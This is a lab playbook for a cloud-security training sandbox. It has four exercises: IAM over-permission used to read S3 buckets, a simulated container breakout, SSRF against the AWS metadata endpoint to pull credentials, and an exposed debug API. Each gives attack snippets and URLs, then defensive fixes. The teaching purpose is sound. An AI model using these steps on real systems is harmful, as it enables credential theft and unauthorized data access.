# 🧪 AI Sandbox Lab Playbook

This playbook provides structured lab scenarios for testing cloud security vulnerabilities safely within the AI Sandbox environment.

---

## 🔬 Lab 1: IAM Privilege Escalation (AWS)

**Objective**: Exploit an over-permissive IAM role attached to the execution pod to list and access S3 buckets.

### 📝 Scenario
The application allows running python scripts in a Kubernetes pod. This pod uses an IAM Role for Service Accounts (IRSA) that has `s3:ListAllMyBuckets` and `s3:GetObject` on a sensitive bucket.

### 🎯 Steps
1.  **Submit the Attack Script**:
    Use the scanner to inject a script that queries the AWS API.
    ```python
    import boto3
    s3 = boto3.client('s3')
    print(s3.list_buckets())
    ```
2.  **Observe Results**:
    The logs will show a list of S3 buckets, including one named `sensitive-financial-logs`.
3.  **Escalate**:
    Try to read a file from that bucket.
    ```python
    obj = s3.get_object(Bucket='sensitive-financial-logs', Key='admin-creds.txt')
    print(obj['Body'].read().decode('utf-8'))
    ```
4.  **Success Condition**:
    You successfully retrieve the "fake" admin credentials from the S3 bucket.

### 🛡️ Defense Insight
*   **Principle of Least Privilege**: The pod should only have access to the specific buckets it *needs* for operation, not `*` or listing all buckets.
*   **Fix**: Scope the IAM policy to `arn:aws:s3:::specific-app-bucket/*`.

---

## 🔬 Lab 2: Container Breakout (Simulation)

**Objective**: Attempt to access the host node's filesystem or adjacent containers (simulated).

### 📝 Scenario
The container runs as `root` (UID 0) and has the `CAP_SYS_ADMIN` capability enabled (intentional misconfiguration).

### 🎯 Steps
1.  **Submit the Attack Script**:
    Attempt to mount the host filesystem.
    ```python
    import os
    # Try to list host root if mounted
    print(os.listdir("/host_mnt/etc/")) 
    ```
2.  **Observe Results**:
    If successful, you might see the host's `/etc/passwd`. (Note: In the safe sandbox, this is simulated or restricted to a specific safe directory).
3.  **Success Condition**:
    Listing files outside the container's specialized root.

### 🛡️ Defense Insight
*   **Run as Non-Root**: Always set `runAsUser: 1000` in your PodSecurityContext.
*   **Drop Capabilities**: Explicitly drop `ALL` capabilities and only add what is strictly necessary (never `SYS_ADMIN`).

---

## 🔬 Lab 3: Metadata Service Exposure (SSRF)

**Objective**: Access the AWS Instance Metadata Service (IMDS) to steal EC2 credentials.

### 📝 Scenario
The application acts as a proxy and fetches URLs provided by the user without validation.

### 🎯 Steps
1.  **Input Target URL**:
    Submit the following URL to the scanner's "Target URL" field or via a script:
    `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
2.  **Observe Results**:
    The application returns the Role Name.
3.  **Escalate**:
    Append the role name to get the keys:
    `http://169.254.169.254/latest/meta-data/iam/security-credentials/WorkerRole`
4.  **Success Condition**:
    You see `AccessKeyId`, `SecretAccessKey`, and `Token`.

### 🛡️ Defense Insight
*   **IMDSv2**: Enforce IMDS Session Tokens (IMDSv2) which requires a `PUT` request with a header, blocking simple SSRF GET requests.
*   **Network Policy**: Block access to `169.254.169.254` from application pods using Kubernetes Network Policies.

---

## 🔬 Lab 4: Sensitive Data Exposure (API)

**Objective**: Discover an unauthenticated API endpoint leaking user data.

### 📝 Scenario
An oversight in the Flask backend route definition left a debug endpoint open.

### 🎯 Steps
1.  **Recon**:
    Run the "Directory Bruteforce" module in the Security Scanner.
2.  **Observe Results**:
    The scanner finds `/api/v1/debug/users`.
3.  **Exploit**:
    Navigate to that URL or use `curl`.
    ```bash
    curl http://localhost:5000/api/v1/debug/users
    ```
4.  **Success Condition**:
    JSON response containing simulated user emails and hashed passwords.

### 🛡️ Defense Insight
*   **Route Audits**: Regularly review all API routes.
*   **Disable Debug Mode**: Ensure `FLASK_ENV=production` disables debug routes.
*   **Authentication Middleware**: Apply `@login_required` decorator to *all* endpoints by default.
